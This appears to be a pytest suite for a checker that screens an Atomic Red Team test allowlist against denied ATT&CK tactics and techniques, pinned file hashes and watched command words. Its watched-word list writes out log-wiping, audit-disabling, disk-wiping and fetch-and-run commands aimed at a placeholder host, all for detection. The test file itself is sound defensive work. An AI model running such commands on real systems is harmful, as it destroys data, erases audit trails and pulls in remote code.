"""scripts/check_repo.py screens the emulate lane's Atomic test allowlist against a reviewed technique table.

`check_emulate_screen` reads containers/invoke-atomic/allowlist.yaml and config/emulate-techniques.yaml. It refuses an
allowlisted test whose technique has no reviewed row in the table, whose technique (or the parent of a sub-technique)
is a denied technique, or whose reviewed tactics hold a denied tactic: Command and Control, Impact, Defense Impairment,
and the log-clear and defender-tampering techniques by id. The gate refuses a call by the same ids
(policy/gate.rego denied_atomic_techniques), which the pin on the denied set below holds to them.
"""

import hashlib
import importlib.util
import re
import shutil
from pathlib import Path

import pytest
import yaml

REPO = Path(__file__).resolve().parents[1]
TABLE = REPO / "config" / "emulate-techniques.yaml"
ALLOWLIST = REPO / "containers/invoke-atomic" / "allowlist.yaml"
DOCKERFILE = REPO / "containers/invoke-atomic" / "Dockerfile"
FIXTURES = REPO / "tests" / "fixtures" / "invoke-atomic"


def load():
    spec = importlib.util.spec_from_file_location("check_repo_under_test", REPO / "scripts" / "check_repo.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


@pytest.fixture(scope="module")
def mod():
    return load()


def screen(mod, allowlist: str | None = None, table: str | None = None, dockerfile: str | None = None,
           fixtures: Path | None = None, **more: str) -> list[str]:
    """check_emulate_screen's errors. A test's own fixtures folder is about T1082's copy, so the shipped copies of the
    other allowlisted techniques are put beside whatever it wrote, and its errors are T1082's alone."""
    if fixtures is not None:
        for copy in FIXTURES.glob("T*.yaml"):
            if copy.name != "T1082.yaml" and not (fixtures / copy.name).exists():
                (fixtures / copy.name).write_bytes(copy.read_bytes())
    errors: list[str] = []
    mod.check_emulate_screen(errors, allowlist=allowlist, table=table, dockerfile=dockerfile, fixtures=fixtures, **more)
    return errors


def allowlist_of(*tests: tuple[str, str]) -> str:
    return yaml.safe_dump({"format": "knight-atomic-allowlist/1",
                           "tests": [{"technique": t, "guid": g, "name": "a test"} for t, g in tests]})


def table_with(**rows: list[str]) -> str:
    """The shipped table with `rows` (technique id to its tactics) added to its techniques."""
    data = yaml.safe_load(TABLE.read_text(encoding="utf-8"))
    for technique, tactics in rows.items():
        data["techniques"][technique.replace("_", ".")] = {"name": "a technique", "tactics": tactics,
                                                            "file_sha256": "0" * 64}
    return yaml.safe_dump(data)


GUID = "deadbeef-cafe-4bad-beef-feedfacec0de"  # a stand-in, in no Atomic test


# --- the pin: the denied set ------------------------------------------------------------------------------------------

def test_the_denied_set_holds_command_and_control_impact_defense_impairment_and_indicator_removal(mod):
    data = yaml.safe_load(TABLE.read_text(encoding="utf-8"))
    assert {"TA0011", "TA0040", "TA0112"} <= set(data["denied_tactics"])
    assert {"T1070", "T1685", "T1485", "T1486", "T1490"} <= set(data["denied_techniques"])


def page_sets() -> tuple[set[str], set[str]]:
    """The denied tactics and techniques docs/tools/emulate.md writes as data, read from the one fenced block that
    holds the invoke-atomic run profile, so a second sketch elsewhere on the page cannot take the pin's place."""
    page = (REPO / "docs" / "tools" / "emulate.md").read_text(encoding="utf-8")
    blocks = [b for b in re.findall(r"^```yaml\n(.*?)^```", page, re.M | re.S) if "id: invoke-atomic.run" in b]
    assert len(blocks) == 1
    tactics = re.findall(r"^denied_tactics: \[([^\]]*)\]", blocks[0], re.M)
    techniques = re.findall(r"^denied_techniques: \[([^\]]*)\]", blocks[0], re.M)
    assert len(tactics) == len(techniques) == 1
    return ({s.strip() for s in tactics[0].split(",")}, {s.strip() for s in techniques[0].split(",")})


def test_the_denied_set_is_the_one_the_emulate_page_names_and_nothing_else():
    """docs/tools/emulate.md's profile example writes the denied tactics and techniques as data; the table holds the
    same two sets, so neither the page nor the table can drift alone."""
    tactics, techniques = page_sets()
    data = yaml.safe_load(TABLE.read_text(encoding="utf-8"))
    assert set(data["denied_tactics"]) == tactics
    assert set(data["denied_techniques"]) == techniques


def test_the_checker_floor_is_every_id_the_page_denies(mod):
    """The floor in code is the page's whole list, so one commit that drops an id from both the page and the table
    still fails the checker's own floor."""
    tactics, techniques = page_sets()
    assert set(mod.EMULATE_DENIED_TACTICS) == tactics and len(mod.EMULATE_DENIED_TACTICS) == len(tactics)
    assert set(mod.EMULATE_DENIED_TECHNIQUES) == techniques and len(mod.EMULATE_DENIED_TECHNIQUES) == len(techniques)
    assert "T1562" in techniques  # revoked by ATT&CK 20.1, denied by id so an older Atomic pin cannot run its tests


def test_the_shipped_allowlist_and_table_pass(mod):
    assert screen(mod) == []


def test_every_shipped_allowlisted_technique_has_a_reviewed_row():
    listed = {t["technique"] for t in yaml.safe_load(ALLOWLIST.read_text(encoding="utf-8"))["tests"]}
    rows = yaml.safe_load(TABLE.read_text(encoding="utf-8"))["techniques"]
    assert listed <= set(rows)


# --- the allowlist layer ----------------------------------------------------------------------------------------------

def test_an_allowlist_entry_in_a_denied_tactic_is_refused(mod):
    errors = screen(mod, allowlist=allowlist_of(("T1033", GUID)), table=table_with(T1033=["TA0011"]))
    assert errors == [f"containers/invoke-atomic/allowlist.yaml: test {GUID} (T1033) is in the denied tactic TA0011; the emulate "
                      "lane runs no command and control, impact or defense impairment test"]


def test_a_technique_with_one_denied_tactic_among_allowed_ones_is_refused(mod):
    errors = screen(mod, allowlist=allowlist_of(("T1543", GUID)), table=table_with(T1543=["TA0003", "TA0004", "TA0040"]))
    assert len(errors) == 1 and "denied tactic TA0040" in errors[0]


def test_a_log_clear_technique_is_refused_by_id(mod):
    errors = screen(mod, allowlist=allowlist_of(("T1070", GUID)), table=table_with(T1070=["TA0005"]))
    assert errors == [f"containers/invoke-atomic/allowlist.yaml: test {GUID} (T1070) is the denied technique T1070; the emulate "
                      "lane runs no test that clears logs, tampers with the defender, does damage or opens command and control"]


def test_a_sub_technique_of_a_denied_technique_is_refused(mod):
    errors = screen(mod, allowlist=allowlist_of(("T1070.004", GUID)), table=table_with(T1070_004=["TA0005"]))
    assert len(errors) == 1 and "the denied technique T1070" in errors[0]


def test_a_technique_with_no_reviewed_row_is_refused(mod):
    errors = screen(mod, allowlist=allowlist_of(("T1033", GUID)))
    assert errors == [f"containers/invoke-atomic/allowlist.yaml: test {GUID} names T1033, which has no reviewed row in "
                      "config/emulate-techniques.yaml, so its tactics are unknown and it is refused"]


def test_a_t1562_sub_technique_is_refused_even_with_an_allowed_tactic(mod):
    """T1562 Impair Defenses was split into T1685 to T1690 by ATT&CK 20.1; an Atomic pin older than the split files
    its defender-tampering tests under T1562.xxx, which a row may give the allowed TA0005."""
    errors = screen(mod, allowlist=allowlist_of(("T1562.001", GUID)), table=table_with(T1562_001=["TA0005"]))
    assert errors == [f"containers/invoke-atomic/allowlist.yaml: test {GUID} (T1562.001) is the denied technique T1562; the "
                      "emulate lane runs no test that clears logs, tampers with the defender, does damage or opens command and control"]


def test_a_sub_technique_takes_no_row_from_its_parent(mod):
    """T1082 has a row; T1082.999 does not, and is refused: a sub-technique may sit under other tactics."""
    errors = screen(mod, allowlist=allowlist_of(("T1082.999", GUID)))
    assert len(errors) == 1 and "no reviewed row" in errors[0]


def test_every_bad_entry_is_named(mod):
    errors = screen(mod, allowlist=allowlist_of(("T1070", GUID), ("T1033", GUID), ("T1082", GUID)),
                    table=table_with(T1070=["TA0005"]))
    assert len(errors) == 2
    assert "(T1070) is the denied technique T1070" in errors[0]
    assert "names T1033, which has no reviewed row" in errors[1]


# --- the table itself -------------------------------------------------------------------------------------------------

@pytest.mark.parametrize("change, said", [
    (lambda d: d.pop("denied_tactics"), "must be a map of"),
    (lambda d: d.update(format="knight-emulate-screen/2"), "must be a map of"),
    (lambda d: d.update(extra=1), "must be a map of"),
    (lambda d: d["denied_tactics"].append("TA11"), "is not a tactic id"),
    (lambda d: d["denied_techniques"].append("T10700"), "is not a technique id"),
    (lambda d: d["denied_techniques"].append("T1070"), "names T1070 twice"),
    (lambda d: d["techniques"].update({"T1082": {"name": "x", "tactics": [], "file_sha256": "0" * 64}}), "must name its tactics"),
    (lambda d: d["techniques"].update({"T1082": {"name": "x", "tactics": ["Discovery"], "file_sha256": "0" * 64}}), "is not a tactic id"),
    (lambda d: d["techniques"].update({"T1082": {"name": "", "tactics": ["TA0007"], "file_sha256": "0" * 64}}), "must name its tactics"),
    (lambda d: d["techniques"].update({"T1082": {"tactics": ["TA0007"], "name": "x", "more": 1}}), "must name its tactics"),
    (lambda d: d["techniques"].update({"X1": {"name": "x", "tactics": ["TA0007"], "file_sha256": "0" * 64}}), "is not a technique id"),
    (lambda d: d["techniques"]["T1082"].update(file_sha256="ab" * 31), "must name its tactics and its file"),
    (lambda d: d["techniques"]["T1082"].pop("file_sha256"), "must name its tactics and its file"),
])
def test_a_malformed_table_is_refused(mod, change, said):
    data = yaml.safe_load(TABLE.read_text(encoding="utf-8"))
    change(data)
    errors = screen(mod, table=yaml.safe_dump(data))
    assert errors and all(e.startswith("config/emulate-techniques.yaml: ") for e in errors)
    assert any(said in e for e in errors), errors


# Every technique ATT&CK Enterprise v20.1 files under each denied tactic, read from the ID column of
# https://attack.mitre.org/tactics/TA0011/, /TA0040/ and /TA0112/ on 2026-12-12 (the pages say v20.1). The tactic check
# reads tactics a person types into a row; each of these is denied by id too, so a mistyped row cannot let one through.
ATTACK_20_1 = {
    "TA0011": ("T1001", "T1008", "T1071", "T1090", "T1092", "T1095", "T1102", "T1104", "T1105", "T1132", "T1205",
               "T1219", "T1568", "T1571", "T1572", "T1573", "T1659", "T1665"),
    "TA0040": ("T1485", "T1486", "T1489", "T1490", "T1491", "T1495", "T1496", "T1498", "T1499", "T1529", "T1531",
               "T1561", "T1565", "T1657", "T1667"),
    "TA0112": ("T1112", "T1207", "T1222", "T1484", "T1553", "T1556", "T1578", "T1599", "T1600", "T1601", "T1647",
               "T1666", "T1685", "T1686", "T1687", "T1688", "T1689", "T1690"),
}
# Every id ATT&CK has retired that leads to one of the floor's, or stood under a denied tactic, from MITRE's own release file
# (enterprise-attack-20.1.json of its attack-stix-data repository, SHA-256 539a843a7b53..., read 2026-12-25): the revoked-by
# links followed to their end, and the two deprecated ids of Command and Control, T1026 and T1043.
RETIRED_20_1 = (
    "T1024", "T1026", "T1032", "T1043", "T1065", "T1079", "T1094", "T1172", "T1188", "T1483", "T1487", "T1488",
    "T1492", "T1493", "T1494", "T1054", "T1089", "T1116", "T1130", "T1144", "T1148", "T1150", "T1162", "T1174",
    "T1198", "T1536", "T1547.011", "T1099", "T1107", "T1126", "T1146", "T1192", "T1193", "T1194", "T1656", "T1672",
)
FLOOR = [("denied_tactics", i) for i in ("TA0011", "TA0040", "TA0112")] + [
    ("denied_techniques", i) for i in sorted({*ATTACK_20_1["TA0011"], *ATTACK_20_1["TA0040"], *ATTACK_20_1["TA0112"],
                                              "T1070", "T1562", "T1566", "T1598", "T1534", "T1684", *RETIRED_20_1})]


@pytest.mark.parametrize("tactic", sorted(ATTACK_20_1))
def test_every_technique_attack_files_under_a_denied_tactic_is_denied_by_id(mod, tactic):
    tactics, techniques = page_sets()
    assert tactic in tactics
    assert set(ATTACK_20_1[tactic]) <= techniques
    assert set(ATTACK_20_1[tactic]) <= set(mod.EMULATE_DENIED_TECHNIQUES)


def test_every_id_attack_retired_into_a_denied_technique_is_denied_by_id(mod):
    # Each passed before with a row typed from its retired page, whose tactic is not a denied one: only the allowlist's reader stood there.
    _, techniques = page_sets()
    assert len(set(RETIRED_20_1)) == 36 and set(RETIRED_20_1) <= techniques and set(RETIRED_20_1) <= set(mod.EMULATE_DENIED_TECHNIQUES)
    for technique in RETIRED_20_1:
        errors = screen(mod, allowlist=allowlist_of((technique, GUID)), table=table_with(**{technique: ["TA0005"]}))
        assert len(errors) == 1 and f"is the denied technique {technique}; the emulate lane runs no " in errors[0], (technique, errors)
        assert ("social engineering" in errors[0]) == (technique in ("T1192", "T1193", "T1194", "T1656", "T1672")), technique


@pytest.mark.parametrize("technique", ["T1105", "T1687", "T1495", "T1667"])
def test_a_denied_tactics_technique_with_a_mistyped_row_is_refused_by_id(mod, technique):
    """The read's cases: a Command and Control, defender impairment or Impact technique whose row a person typed with
    an allowed tactic alone."""
    errors = screen(mod, allowlist=allowlist_of((technique, GUID)), table=table_with(**{technique: ["TA0002"]}))
    assert errors == [f"containers/invoke-atomic/allowlist.yaml: test {GUID} ({technique}) is the denied technique {technique}; the "
                      "emulate lane runs no test that clears logs, tampers with the defender, does damage or opens command and control"]


@pytest.mark.parametrize("key, gone", FLOOR)
def test_a_table_that_denies_less_than_the_floor_is_refused(mod, key, gone):
    data = yaml.safe_load(TABLE.read_text(encoding="utf-8"))
    data[key].remove(gone)
    assert screen(mod, table=yaml.safe_dump(data)) == [
        f"config/emulate-techniques.yaml: {key} must hold {gone}, which the emulate lane denies by name "
        "(docs/tools/emulate.md)"]


@pytest.mark.parametrize("value", ["TA0011, TA0040, TA0112", ["TA0011", "TA0040", "TA0112 "]])
def test_a_bad_denied_list_is_named_once(mod, value):
    """A denied list that is not a list, or holds a bad id, is named for that, and the floor is not read off it."""
    data = yaml.safe_load(TABLE.read_text(encoding="utf-8"))
    data["denied_tactics"] = value
    errors = screen(mod, table=yaml.safe_dump(data))
    assert len(errors) == 1 and "must hold" not in errors[0]


ALLOWLIST_FAULT = ("containers/invoke-atomic/allowlist.yaml: must be a map of format knight-atomic-allowlist/1 and tests, a list "
                   "of technique, guid and name rows, for the emulate screen to read")
ROW = "{technique: T1082, guid: cccb070c-df86-4216-a5bc-9fb60c74e27c, name: List OS Information}"


@pytest.mark.parametrize("text", [
    "format: knight-atomic-allowlist/1\ntests: {}\n",
    f"format: knight-atomic-allowlist/2\ntests: [{ROW}]\n",
    f"tests: [{ROW}]\n",
    f"format: knight-atomic-allowlist/1\ntests: [{ROW}]\nmore: 1\n",
    "format: knight-atomic-allowlist/1\ntests: [{technique: T1082, name: List OS Information}]\n",
    "format: knight-atomic-allowlist/1\ntests: [{technique: T1082, guid: 1, name: List OS Information}]\n",
    "format: knight-atomic-allowlist/1\ntests: [{technique: T1082, guid: g, name: n, more: 1}]\n",
    "format: knight-atomic-allowlist/1\ntests: [T1082]\n",
])
def test_a_malformed_allowlist_is_refused(mod, text):
    assert screen(mod, allowlist=text) == [ALLOWLIST_FAULT]


@pytest.mark.parametrize("text", [
    # run.ps1 reads the allowlist into hashtables whose keys ignore case: a later Tests or Technique would be the one
    # the image runs, not the one this check read.
    f"format: knight-atomic-allowlist/1\ntests: [{ROW}]\nTests: [{{technique: T1070, guid: g, name: n}}]\n",
    "format: knight-atomic-allowlist/1\ntests: [{technique: T1082, Technique: T1070, guid: g, name: n}]\n",
    f"format: knight-atomic-allowlist/1\ntests: [{ROW}]\ntests: []\n",
    "allowlist: [\n",
])
def test_an_allowlist_with_a_key_repeated_in_any_case_or_bad_yaml_cannot_be_read(mod, text):
    errors = screen(mod, allowlist=text)
    assert len(errors) == 1 and errors[0].startswith("containers/invoke-atomic/allowlist.yaml: cannot be read: ")


def test_a_table_row_repeated_further_down_cannot_be_read(mod):
    """A second row for the same technique would win unseen in a plain load; here it refuses the table."""
    text = TABLE.read_text(encoding="utf-8") + "  T1082: {name: System Information Discovery, tactics: [TA0011]}\n"
    errors = screen(mod, table=text)
    assert len(errors) == 1 and errors[0].startswith("config/emulate-techniques.yaml: cannot be read: ")
    assert "repeated" in errors[0]


def test_an_unreadable_table_is_refused(mod):
    errors = screen(mod, table="techniques: [")
    assert len(errors) == 1 and errors[0].startswith("config/emulate-techniques.yaml: cannot be read")


def test_the_check_runs_in_the_checker():
    text = (REPO / "scripts" / "check_repo.py").read_text(encoding="utf-8")
    assert "    check_emulate_screen(errors)\n" in text.split("def run(", 1)[1]


# --- the file behind each allowlisted name ---------------------------------------------------
# The Atomic runner loads /opt/atomics/<name>/<name>.yaml by the name it is given and never compares the file's own
# attack_technique with it, so the check binds each allowlisted technique to the one file the image holds for it.

T1082_SHA = hashlib.sha256((FIXTURES / "T1082.yaml").read_bytes()).hexdigest()
T1082_ADD = next(line for line in DOCKERFILE.read_text(encoding="utf-8").splitlines() if "/opt/atomics/T1082/" in line)
LOG_CLEAR = "ADD --checksum=sha256:{sha} https://raw.githubusercontent.com/redcanaryco/atomic-red-team/" \
            "a0e3f9bc69fed2fd711bd1f1aa87a40c33482fe6/atomics/{src}/{src}.yaml /opt/atomics/{dst}/{dst}.yaml"


def dockerfile_with(old: str, new: str) -> str:
    text = DOCKERFILE.read_text(encoding="utf-8")
    assert text.count(old) == 1
    return text.replace(old, new)


def table_pinning(sha: str) -> str:
    data = yaml.safe_load(TABLE.read_text(encoding="utf-8"))
    data["techniques"]["T1082"]["file_sha256"] = sha
    return yaml.safe_dump(data)


def test_the_table_pins_the_sha256_of_the_file_the_dockerfile_fetches_and_the_fixture_is_that_file():
    data = yaml.safe_load(TABLE.read_text(encoding="utf-8"))
    assert data["techniques"]["T1082"]["file_sha256"] == T1082_SHA
    assert f"--checksum=sha256:{T1082_SHA} " in T1082_ADD


def test_another_techniques_file_fetched_under_an_allowed_name_is_refused(mod):
    line = LOG_CLEAR.format(sha=T1082_SHA, src="T1070.002", dst="T1082")
    errors = screen(mod, dockerfile=dockerfile_with(T1082_ADD, line))
    assert any("containers/invoke-atomic/Dockerfile:" in e and "the same technique at both ends" in e for e in errors), errors


@pytest.mark.parametrize("line", [
    'RUN --network=none ["/bin/mv", "/opt/atomics/T1070.002", "/opt/atomics/T1082"]',
    "COPY T1082.yaml /opt/atomics/T1082/T1082.yaml",
])
def test_any_other_line_that_names_a_path_under_the_atomics_folder_is_refused(mod, line):
    errors = screen(mod, dockerfile=dockerfile_with(T1082_ADD, T1082_ADD + "\n" + line))
    assert any("containers/invoke-atomic/Dockerfile:" in e and "a line naming the Atomic folder" in e for e in errors)


def test_a_technique_file_the_allowlist_does_not_name_is_refused(mod):
    other = LOG_CLEAR.format(sha="1" * 64, src="T1070.002", dst="T1070.002")
    errors = screen(mod, dockerfile=dockerfile_with(T1082_ADD, T1082_ADD + "\n" + other))
    assert errors == ["containers/invoke-atomic/Dockerfile: fetches the Atomic file of T1070.002, which containers/invoke-atomic/allowlist.yaml "
                      "does not name; the image holds the files of the allowlisted techniques and no other"]


@pytest.mark.parametrize("count", [0, 2])
def test_an_allowlisted_technique_fetched_by_other_than_one_line_is_refused(mod, count):
    errors = screen(mod, dockerfile=dockerfile_with(T1082_ADD, "\n".join([T1082_ADD] * count)))
    assert errors == [f"containers/invoke-atomic/Dockerfile: containers/invoke-atomic/allowlist.yaml names T1082, which {count} ADD lines "
                      "fetch; it must be one"]


def test_a_fetched_file_whose_sha256_is_not_the_tables_pin_is_refused(mod):
    errors = screen(mod, table=table_pinning("2" * 64))
    assert errors == [f"config/emulate-techniques.yaml: T1082 pins file_sha256 {'2' * 64}, and containers/invoke-atomic/Dockerfile "
                      f"fetches {T1082_SHA}; a new file is a new review of its row"]


def test_a_technique_with_no_copy_of_its_file_is_refused(mod, tmp_path):
    errors = screen(mod, fixtures=tmp_path)
    assert errors == ["tests/fixtures/invoke-atomic/T1082.yaml: no copy of the Atomic file the image holds for T1082, "
                      "so its technique and tests cannot be read"]


def test_a_copy_that_is_not_the_pinned_file_is_refused(mod, tmp_path):
    (tmp_path / "T1082.yaml").write_bytes((FIXTURES / "T1082.yaml").read_bytes() + b"\n")
    errors = screen(mod, fixtures=tmp_path)
    assert errors == [f"tests/fixtures/invoke-atomic/T1082.yaml: is not the file containers/invoke-atomic/Dockerfile pins for "
                      f"T1082 (SHA-256 {T1082_SHA})"]


class _AtomicDumper(yaml.SafeDumper):
    """Writes only the forms scripts/make_atomic_json.py reads: text quoted or as a literal block, an empty null, no
    alias and no wrapped line."""

    def ignore_aliases(self, data):
        return True

    def analyze_scalar(self, scalar):
        # PyYAML writes text with a space before a line feed, as some commands have, as escapes unless told a block holds it.
        analysis = super().analyze_scalar(scalar)
        analysis.allow_block = "\n" in scalar
        return analysis


_AtomicDumper.add_representer(str, lambda dumper, text: dumper.represent_scalar(
    "tag:yaml.org,2002:str", text, style="|" if "\n" in text else "'"))
_AtomicDumper.add_representer(type(None), lambda dumper, _: dumper.represent_scalar("tag:yaml.org,2002:null", ""))


def atomic_yaml(data: dict) -> str:
    return yaml.dump(data, Dumper=_AtomicDumper, width=10**6, sort_keys=False)


def pinned_as(tmp_path: Path, text: str) -> dict:
    """The check's inputs with `text` as the file the image holds for T1082: its copy, its ADD and its table pin."""
    (tmp_path / "T1082.yaml").write_text(text, encoding="utf-8")
    sha = hashlib.sha256(text.encode("utf-8")).hexdigest()
    return {"fixtures": tmp_path, "table": table_pinning(sha),
            "dockerfile": dockerfile_with(T1082_ADD, T1082_ADD.replace(T1082_SHA, sha))}


def test_a_file_of_another_technique_under_an_allowed_name_is_refused(mod, tmp_path):
    text = (FIXTURES / "T1082.yaml").read_text(encoding="utf-8").replace("attack_technique: T1082",
                                                                         "attack_technique: T1070.002", 1)
    errors = screen(mod, **pinned_as(tmp_path, text))
    assert errors == ["tests/fixtures/invoke-atomic/T1082.yaml: is the Atomic file of T1070.002, not of T1082, so the "
                      "image would run another technique's tests under an allowlisted name"]


@pytest.mark.parametrize("times", [0, 2])
def test_an_allowlisted_guid_the_file_holds_other_than_once_is_refused(mod, tmp_path, times):
    guid = "cccb070c-df86-4216-a5bc-9fb60c74e27c"
    data = yaml.safe_load((FIXTURES / "T1082.yaml").read_text(encoding="utf-8"))
    (test,) = [x for x in data["atomic_tests"] if x["auto_generated_guid"] == guid]
    data["atomic_tests"] = [x for x in data["atomic_tests"] if x is not test] + [test] * times
    errors = screen(mod, **pinned_as(tmp_path, atomic_yaml(data)))
    assert errors == [f"tests/fixtures/invoke-atomic/T1082.yaml: holds the allowlisted test {guid} {times} times; it "
                      "must hold it once"]


# The pinned module picks tests with PowerShell's -contains, which ignores case: a second test
# under the allowlisted guid in capitals would run beside the reviewed one. Each case passed before the fix.
# A character PowerShell's comparison gives no weight, such as a soft hyphen, cannot be in the file: its reader takes
# printable ASCII alone (the test after this one).
@pytest.mark.parametrize("spelling", [str.upper, str.title], ids=["capitals", "title"])
def test_a_second_test_under_the_allowlisted_guid_in_another_spelling_is_refused(mod, tmp_path, spelling):
    guid = "cccb070c-df86-4216-a5bc-9fb60c74e27c"
    data = yaml.safe_load((FIXTURES / "T1082.yaml").read_text(encoding="utf-8"))
    (test,) = [x for x in data["atomic_tests"] if x["auto_generated_guid"] == guid]
    assert spelling(guid) != guid
    data["atomic_tests"].append(test | {"auto_generated_guid": spelling(guid), "name": "Unreviewed"})
    errors = screen(mod, **pinned_as(tmp_path, atomic_yaml(data)))
    assert errors == [f"tests/fixtures/invoke-atomic/T1082.yaml: holds a second test whose guid is {guid} in another "
                      "spelling; the image's module compares guids with no regard to case, so it would run that one too, "
                      "unreviewed"]


def test_the_copy_is_read_by_the_reader_that_writes_the_images_tree(mod, tmp_path):
    # The copy was read with no cap on its size or depth, and by other rules than the stored tree's.
    # Each file below passed the reading before the fix.
    text = (FIXTURES / "T1082.yaml").read_text(encoding="utf-8")
    guid = "cccb070c-df86-4216-a5bc-9fb60c74e27c"
    deep = "x:\n" + "".join("  " * n + "- a:\n" for n in range(1, 12))
    for changed, said in (
            (text + "# " + "a" * mod.make_atomic_json.MAX_BYTES + "\n", f"the file is over {mod.make_atomic_json.MAX_BYTES} bytes"),
            (text + deep, "nests deeper than"),
            (text + "x: [1, 2]\n", "writes a list or mapping in brackets"),
            (text.replace(guid, guid.replace("-", "\u00ad-", 1), 1), "holds a byte that is not printable ASCII")):
        assert changed != text
        [error] = screen(mod, **pinned_as(tmp_path, changed))
        assert error.startswith("tests/fixtures/invoke-atomic/T1082.yaml: cannot be read: ") and said in error, error


def test_an_unreadable_copy_is_refused(mod, tmp_path):
    errors = screen(mod, **pinned_as(tmp_path, "atomic_tests: [\n"))
    assert len(errors) == 1 and errors[0].startswith("tests/fixtures/invoke-atomic/T1082.yaml: cannot be read")


def test_the_files_are_read_only_once_the_screen_passes(mod, tmp_path):
    """A denied or unknown allowlisted technique is named alone, not buried under the file errors it also causes."""
    errors = screen(mod, allowlist=allowlist_of(("T1033", GUID)), fixtures=tmp_path)
    assert len(errors) == 1 and "no reviewed row" in errors[0]


# --- the allowlist's four promises -----------------------------------------------------------
# containers/invoke-atomic/allowlist.yaml's header: every listed test supports linux, needs no elevation, has a cleanup command and
# has no dependencies. A test with no cleanup would leave what it made on the host; one with dependencies would fetch.

PINNED_GUID = "cccb070c-df86-4216-a5bc-9fb60c74e27c"


def pinned_test_changed(change) -> str:
    data = yaml.safe_load((FIXTURES / "T1082.yaml").read_text(encoding="utf-8"))
    (test,) = [x for x in data["atomic_tests"] if x["auto_generated_guid"] == PINNED_GUID]
    change(test)
    return atomic_yaml(data)


@pytest.mark.parametrize("change, said", [
    (lambda t: t.update(supported_platforms=["macos"]), "does not support linux"),
    (lambda t: t["executor"].update(elevation_required=True), "needs elevation"),
    (lambda t: t["executor"].update(elevation_required="yes"), "needs elevation"),
    (lambda t: t["executor"].pop("cleanup_command"), "has no cleanup command"),
    (lambda t: t["executor"].update(cleanup_command="  \n"), "has no cleanup command"),
    (lambda t: t.update(dependencies=[{"description": "x", "get_prereq_command": "curl x"}]), "has dependencies"),
    (lambda t: t.update(dependency_executor_name="sh"), "has dependencies"),
    (lambda t: t.update(executor="sh"), "has no executor"),
    (lambda t: t.update(name="Another Test"), "is named 'Another Test' in its file"),
])
def test_an_allowlisted_test_that_breaks_a_promise_of_the_allowlist_is_refused(mod, tmp_path, change, said):
    errors = screen(mod, **pinned_as(tmp_path, pinned_test_changed(change)))
    assert len(errors) == 1, errors
    assert errors[0].startswith(f"tests/fixtures/invoke-atomic/T1082.yaml: the allowlisted test {PINNED_GUID} ")
    assert said in errors[0], errors


def test_the_pinned_test_keeps_every_promise(mod, tmp_path):
    assert screen(mod, **pinned_as(tmp_path, pinned_test_changed(lambda t: None))) == []


# --- the words a person reads a test for ---------------------------------------------------
# A technique id is a label: a test filed under T1082 could clear logs and pass every check above. A few plain words in what
# a test runs now need a reason a person wrote. It catches a slip; a command that hides its word still passes.
WATCHED = [("/var/log", "find /var/log -type f -delete"), ("history -c", "history -c"), ("history -c", "history  -wc"),
           ("HISTFILE", "unset HISTFILE"), ("journalctl --vacuum", "journalctl --rotate --vacuum-time=1s"),
           ("auditctl", "auditctl -e 0"), ("systemctl stop", "systemctl --now stop rsyslog"), ("systemctl stop", "SYSTEMCTL STOP rsyslog"),
           ("shred", "shred -u /tmp/x"), ("mkfs", "mkfs.ext4 /dev/sdb"), ("dd of=/dev", "dd if=/dev/zero of=/dev/sda"),
           ("curl", "curl http://192.0.2.1/x"), ("wget", "wget -q http://192.0.2.1/x"), ("history -c", "history \\\n  -c"),
           # The commonest way to clear a shell's history, and the other verbs that stop a service.
           ("_history", "rm -f ~/.bash_history"), ("_history", ": > ~/.zsh_history"), ("systemctl stop", "systemctl disable --now auditd"),
           ("systemctl stop", "systemctl mask rsyslog"), ("systemctl stop", "systemctl kill -s KILL rsyslog"), ("service stop", "service rsyslog stop"),
           # The other ways to wipe a disk.
           ("wipefs", "wipefs -a /dev/sda"), ("blkdiscard", "blkdiscard /dev/nvme0n1"), ("> /dev/disk", "cat /dev/zero > /dev/sda"),
           ("> /dev/disk", "cat /dev/zero >'/dev/nvme0n1'"), ("> /dev/disk", "yes | tee /dev/vda"), ("> /dev/disk", "cat x >| /dev/vdb"),
           # What else fetches, and what reaches a host that is not the test's own.
           ("invoke-webrequest", "iex (New-Object Net.WebClient).DownloadString('http://192.0.2.1/x')"), ("invoke-webrequest", "iwr http://192.0.2.1/x"),
           ("git clone", "git clone https://192.0.2.1/x"), ("git clone", "python3 -c 'import urllib.request'"), ("git clone", "apt-get -y install x"),
           ("/dev/tcp", "exec 3<>/dev/tcp/192.0.2.1/80"), ("nc", "nc -z 192.0.2.1 22"), ("ssh", "/usr/bin/scp x y:"),
           ("ping", "for i in $(seq 1 254); do ping -c 1 192.0.2.$i; done")]


def reviewed_table(inputs: dict, reviewed: object) -> dict:
    data = yaml.safe_load(inputs["table"])
    data["techniques"]["T1082"]["reviewed"] = reviewed
    return {**inputs, "table": yaml.safe_dump(data)}


def unread(words: str) -> list[str]:
    return [f"tests/fixtures/invoke-atomic/T1082.yaml: the allowlisted test {PINNED_GUID} holds {words} in its command, its cleanup or an "
            "input's default, and config/emulate-techniques.yaml gives no reason under T1082's reviewed; a person reads the test and writes "
            "one, or the test leaves the allowlist"]


@pytest.mark.parametrize("word, line", WATCHED)
@pytest.mark.parametrize("key", ["command", "cleanup_command"])
def test_a_watched_word_in_what_an_allowlisted_test_runs_needs_a_reviewed_reason(mod, tmp_path, word, line, key):
    inputs = pinned_as(tmp_path, pinned_test_changed(lambda t: t["executor"].update({key: t["executor"][key] + "\n" + line})))
    assert screen(mod, **inputs) == unread(word)
    assert screen(mod, **reviewed_table(inputs, {PINNED_GUID: {word: "read on 2026-12-23: it does what its row says"}})) == []


def test_every_watched_word_has_a_line_here_and_each_missing_one_is_named(mod, tmp_path):
    from knight import emulate_screen

    assert {word for word, _ in WATCHED} == {name for name, _ in emulate_screen.WATCHED_WORDS} and len(emulate_screen.WATCHED_WORDS) == 22
    inputs = pinned_as(tmp_path, pinned_test_changed(lambda t: t["executor"].update(command="curl x; history -c")))
    assert screen(mod, **inputs) == unread("history -c, curl")
    assert screen(mod, **reviewed_table(inputs, {PINNED_GUID: {"curl": "a reason"}})) == unread("history -c")


def test_a_pinned_test_that_fetches_and_runs_a_script_by_powershell_is_named():
    from knight import emulate_screen

    tests = yaml.safe_load((REPO / "tests" / "fixtures" / "invoke-atomic" / "T1082.yaml").read_text(encoding="utf-8"))["atomic_tests"]
    fetching = [t for t in tests if "webclient" in str(t["executor"].get("command", "")).lower()]
    assert len(fetching) >= 10 and all("invoke-webrequest" in emulate_screen.watched_words(t) for t in fetching)
